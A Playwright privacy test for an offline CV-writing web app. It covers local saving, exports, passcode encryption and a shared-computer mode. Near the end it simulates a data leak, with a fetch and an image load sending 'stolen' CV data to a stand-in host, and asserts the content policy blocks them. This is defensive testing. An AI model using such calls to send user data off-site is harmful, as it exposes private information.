// Proves the promise the product makes: a CV is written, saved, drawn and
// downloaded without one byte leaving this site, and the browser itself
// refuses to send any. Runs against the production build: npm run test:privacy
import assert from "node:assert/strict"
import { spawn } from "node:child_process"
import { readFile } from "node:fs/promises"
import { strFromU8, unzipSync } from "fflate"
import { chromium } from "playwright-core"
import { getDocument } from "pdfjs-dist/legacy/build/pdf.mjs"

const PORT = 4179
const origin = `http://localhost:${PORT}`
// The built server, not `vite preview`, which drops the security headers on assets.
const server = spawn(process.execPath, [".output/server/index.mjs"], {
  stdio: "ignore",
  env: { ...process.env, PORT: String(PORT) },
})
let browser

try {
  for (let tries = 0; ; tries++) {
    if (
      await fetch(origin).then(
        (r) => r.ok,
        () => false
      )
    )
      break
    assert(
      tries < 60,
      "the production server did not start; run the build first"
    )
    await new Promise((r) => setTimeout(r, 250))
  }
  browser = await chromium.launch({ channel: "chrome" })
  const context = await browser.newContext({ acceptDownloads: true })
  const outside = []
  const sent = []
  const problems = []
  context.on("request", (request) => {
    const url = request.url()
    if (/^https?:/.test(url) && !url.startsWith(origin)) outside.push(url)
    if (request.postData() || request.method() !== "GET") sent.push(url)
    if (url.includes("Nobuhle")) sent.push(url)
  })
  const page = await context.newPage()
  page.on("console", (m) => m.type() === "error" && problems.push(m.text()))
  page.on("pageerror", (error) => problems.push(String(error)))

  const response = await page.goto(origin)
  const policy = response.headers()["content-security-policy"]
  assert(policy?.includes("default-src 'none'"), "pages must carry the policy")
  assert(!/script-src[^;]*unsafe-inline/.test(policy))
  const second = (await page.request.get(origin)).headers()
  assert.notEqual(
    second["content-security-policy"],
    policy,
    "nonces must change"
  )

  await page.getByRole("link", { name: "Write your CV" }).click()
  await page.getByRole("button", { name: /with Ledger/ }).click()
  await page.getByLabel("Full name").fill("Nobuhle Dlamini")
  await page.getByLabel("Job title").fill("Pastry chef")
  await page.getByRole("button", { name: /^Work/ }).click()
  await page.getByRole("button", { name: "Add a job" }).click()
  // About you has a Job title too; the new job's comes after it.
  await page.getByLabel("Job title").last().fill("Pastry chef")
  await page.getByLabel("Details").fill("Baked 400 croissants a day")
  await page.getByRole("button", { name: "Edit Pastry chef" }).waitFor()
  await page.getByText("Saved on this device").waitFor()

  await page.reload()
  assert.equal(
    await page.getByLabel("Full name").inputValue(),
    "Nobuhle Dlamini"
  )

  await page.getByRole("radio", { name: /^Tips/ }).click()
  await page.getByRole("button", { name: /^No phone or email/ }).click()
  await page.getByRole("textbox", { name: "Phone" }).waitFor()

  // Without internet the app still opens, at any address, with the CV in it.
  await page.getByRole("button", { name: "Edit Pastry chef" }).waitFor()
  await page.evaluate(() => navigator.serviceWorker.ready)
  await context.setOffline(true)
  await page.reload()
  await page.getByRole("button", { name: "Edit Pastry chef" }).waitFor()
  await page.getByLabel("Town or city").fill("Howick")

  // Reading the finished PDF back happens here too, offline like the rest.
  await page.getByRole("radio", { name: "As a computer reads it" }).click()
  await page
    .getByRole("region", { name: "As a computer reads it" })
    .getByText(/Every word came through[^]*Howick/)
    .waitFor()
  await page.getByRole("radio", { name: "As people see it" }).click()

  await page.getByRole("radio", { name: /^Tips/ }).click()
  await page
    .getByRole("textbox", { name: "Compare with a job advert" })
    .fill("Requirements:\n- Pastry chef\n- HACCP certificate")
  await page.getByRole("button", { name: "Compare", exact: true }).click()
  await page.locator("mark", { hasText: "HACCP" }).waitFor()
  await page.getByRole("radio", { name: "Write" }).click()

  const downloading = page.waitForEvent("download")
  await page.getByRole("button", { name: "Download", exact: true }).click()
  await page.getByRole("menuitem", { name: "PDF" }).click()
  const download = await downloading
  assert.equal(download.suggestedFilename(), "Nobuhle-Dlamini-CV.pdf")
  const pdf = await getDocument({
    data: new Uint8Array(await readFile(await download.path())),
    verbosity: 0,
  }).promise
  const { items } = await (await pdf.getPage(1)).getTextContent()
  const text = items.map((i) => i.str).join(" ")
  assert.match(text, /Nobuhle Dlamini/)
  assert.match(text, /Baked 400 croissants a day/)
  assert.match(text, /Howick/)
  assert.doesNotMatch(text, /Naledi/, "the example must never reach a PDF")

  // Wait for the menu to finish closing, or the press lands on it.
  await page.getByRole("menu").waitFor({ state: "detached" })
  const makingWord = page.waitForEvent("download")
  await page.getByRole("button", { name: "Download", exact: true }).click()
  await page.getByRole("menuitem", { name: "Word" }).click()
  const word = await makingWord
  assert.equal(word.suggestedFilename(), "Nobuhle-Dlamini-CV.docx")
  const files = unzipSync(new Uint8Array(await readFile(await word.path())))
  const body = strFromU8(files["word/document.xml"])
  assert.match(body, /Baked 400 croissants a day/)
  assert.doesNotMatch(body, /Naledi/, "nor a Word file")

  // A public copy holds none of what it says it leaves out, hidden or not.
  await page.getByRole("menu").waitFor({ state: "detached" })
  await page.getByRole("textbox", { name: "Email" }).fill("nobuhle@example.com")
  await page.getByRole("textbox", { name: "Phone" }).fill("082 555 0147")
  await page.getByLabel("Town or city").fill("14 Main Road, Howick")
  await page.getByText("Saved on this device").waitFor()
  for (const button of ["Download PDF", "Download Word"]) {
    await page.getByRole("button", { name: "Download", exact: true }).click()
    await page.getByRole("menuitem", { name: "Public copy" }).click()
    const making = page.waitForEvent("download")
    await page.getByRole("button", { name: button, exact: true }).click()
    const copy = await making
    assert.match(copy.suggestedFilename(), /^Nobuhle-Dlamini-CV-public\./)
    const bytes = new Uint8Array(await readFile(await copy.path()))
    let words
    if (button === "Download Word")
      words = Object.values(unzipSync(bytes)).map(strFromU8).join(" ")
    else {
      const file = await getDocument({ data: bytes, verbosity: 0 }).promise
      const content = await (await file.getPage(1)).getTextContent()
      words =
        content.items.map((i) => i.str).join(" ") +
        JSON.stringify(await file.getMetadata())
    }
    assert.match(words, /nobuhle@example\.com/)
    assert.match(words, /Howick/)
    assert.doesNotMatch(words, /Main Road|0147/)
    await page.getByRole("dialog").waitFor({ state: "detached" })
  }
  await context.setOffline(false)

  // A backup brings a deleted CV back, and neither step sends anything.
  await page.getByRole("link", { name: "Your CVs" }).click()
  const backingUp = page.waitForEvent("download")
  await page.getByRole("button", { name: "Back up" }).click()
  const backup = await (await backingUp).path()
  await page
    .getByRole("button", { name: "Options for Nobuhle Dlamini" })
    .click()
  await page.getByRole("menuitem", { name: "Delete" }).click()
  await page.getByRole("button", { name: "Delete CV" }).click()
  await page.getByRole("heading", { name: "Pick a layout to start" }).waitFor()
  await page.getByLabel("Backup file").setInputFiles(backup)
  await page.getByText("1 CV restored.").waitFor()
  await page.getByRole("link", { name: "Open Nobuhle Dlamini" }).waitFor()

  // Both downloads can be brought back in as if they were somebody's old CV.
  for (const old of [await download.path(), await word.path()]) {
    await page.getByRole("link", { name: "Bring in a CV" }).click()
    await page.getByLabel("Your old CV").setInputFiles(old)
    await page.getByRole("heading", { name: "Check what we found" }).waitFor()
    assert.equal(
      await page.getByLabel("Full name").inputValue(),
      "Nobuhle Dlamini"
    )
    await page.getByRole("button", { name: "Make my CV" }).click()
    await page.getByRole("button", { name: "Edit Pastry chef" }).waitFor()
    await page.getByRole("link", { name: "Your CVs" }).click()
  }

  // With a passcode, what is stored can't be read, and a new visit must unlock it.
  const stored = (from) =>
    from.evaluate(async () => {
      const db = await new Promise((resolve, reject) => {
        const request = indexedDB.open("tedcraftcv")
        request.onsuccess = () => resolve(request.result)
        request.onerror = () => reject(request.error)
      })
      const records = await new Promise((resolve) => {
        const request = db.transaction("cvs").objectStore("cvs").getAll()
        request.onsuccess = () => resolve(request.result)
      })
      db.close()
      const readable = (value) =>
        value instanceof ArrayBuffer || ArrayBuffer.isView(value)
          ? new TextDecoder("latin1").decode(value)
          : value
      return {
        count: records.length,
        text: JSON.stringify(records, (_, value) => readable(value)),
        session: JSON.stringify({ ...sessionStorage }),
        local: JSON.stringify({ ...localStorage }),
      }
    })
  const PASSCODE = "three blue kettles"
  assert.match((await stored(page)).text, /Nobuhle/)
  await page.getByRole("button", { name: "Set a passcode" }).click()
  await page.getByLabel("New passcode", { exact: true }).fill(PASSCODE)
  await page.getByLabel("New passcode again").fill(PASSCODE)
  await page.getByRole("button", { name: "Set passcode" }).click()
  await page.getByText("Passcode set.").waitFor()
  const locked = await stored(page)
  assert.equal(locked.count, 3)
  for (const secret of ["Nobuhle", "555 0147", "croissants", "kettles"])
    for (const place of [locked.text, locked.session, locked.local])
      assert(!place.includes(secret), `${secret} is stored in the open`)

  await page.reload()
  await page.getByRole("heading", { name: "Your CVs are locked" }).waitFor()
  assert.doesNotMatch(await page.content(), /Nobuhle/)
  await page.getByLabel("Passcode").fill("three red kettles")
  await page.getByRole("button", { name: "Unlock" }).click()
  await page.getByText("That isn't the passcode.").waitFor()
  await page.getByLabel("Passcode").fill(PASSCODE)
  await page.getByRole("button", { name: "Unlock" }).click()
  await page.getByRole("link", { name: "Open Nobuhle Dlamini" }).first().click()
  // An edit made while unlocked is stored locked too.
  await page.getByLabel("Full name").fill("Zanele Khoza")
  await page.getByText("Saved on this device").waitFor()
  await page.getByRole("link", { name: "Your CVs" }).click()
  await page.getByRole("link", { name: "Open Zanele Khoza" }).waitFor()
  assert.doesNotMatch((await stored(page)).text, /Zanele|Nobuhle/)

  // On a shared computer nothing is stored at all.
  const cafe = await (await browser.newContext()).newPage()
  cafe.on("pageerror", (error) => problems.push(String(error)))
  await cafe.goto(`${origin}/app`)
  await cafe.getByRole("button", { name: "This is a shared computer" }).click()
  await cafe.getByText("Nothing is being saved.").waitFor()
  await cafe.getByRole("button", { name: /with Ledger/ }).click()
  await cafe.getByLabel("Full name").fill("Nobuhle Dlamini")
  await cafe.getByText("Not being saved").waitFor()
  await cafe.waitForTimeout(600)
  const left = await stored(cafe)
  assert.equal(left.count, 0)
  for (const place of [left.session, left.local])
    assert.doesNotMatch(place, /Nobuhle/)
  await cafe.getByRole("link", { name: "Your CVs" }).click()
  await cafe.getByRole("link", { name: "Open Nobuhle Dlamini" }).waitFor()
  await cafe.getByRole("button", { name: "Finish" }).click()
  await cafe.getByRole("button", { name: "Clear everything" }).click()
  await cafe.waitForURL(`${origin}/`)
  await cafe.goBack()
  await cafe.waitForTimeout(600)
  assert.doesNotMatch(await cafe.content(), /Nobuhle/)
  assert.equal((await stored(cafe)).count, 0)
  await cafe.context().close()

  assert.deepEqual(problems, [], "the app must run cleanly under the policy")
  assert.deepEqual(outside, [], "nothing may be requested from another site")
  assert.deepEqual(sent, [], "nothing may be sent, even to our own server")

  // Now try to leak on purpose, as injected code would.
  const tryFetch = async () => {
    try {
      await fetch("https://example.com/?cv=stolen", { mode: "no-cors" })
      return "sent"
    } catch {
      return "blocked"
    }
  }
  assert.equal(await page.evaluate(tryFetch), "blocked")
  const workers = page.workers().filter((w) => w.url().startsWith(origin))
  assert(workers.length >= 2, "expected the PDF maker and the PDF reader")
  for (const worker of workers)
    assert.equal(await worker.evaluate(tryFetch), "blocked", worker.url())
  const [offlineCopy] = context.serviceWorkers()
  assert.equal(await offlineCopy.evaluate(tryFetch), "blocked", "sw.js")
  const kept = await page.evaluate(async () => {
    const texts = []
    for (const name of await caches.keys()) {
      const cache = await caches.open(name)
      for (const request of await cache.keys())
        texts.push(request.url, await (await cache.match(request)).text())
    }
    return texts.join("\n")
  })
  assert.match(kept, /\/assets\//)
  for (const secret of ["Nobuhle", "Zanele", "555 0147"])
    assert(!kept.includes(secret), "the offline copy must hold no CV")
  const image = await page.evaluate(
    () =>
      new Promise((resolve) => {
        const img = new Image()
        document.addEventListener("securitypolicyviolation", () =>
          resolve("blocked")
        )
        img.onload = () => resolve("sent")
        img.src = "https://example.com/stolen.png"
      })
  )
  assert.equal(image, "blocked")

  console.log(
    `Private: ${workers.length + 1} workers checked, nothing left the site.`
  )
} finally {
  await browser?.close()
  server.kill()
}
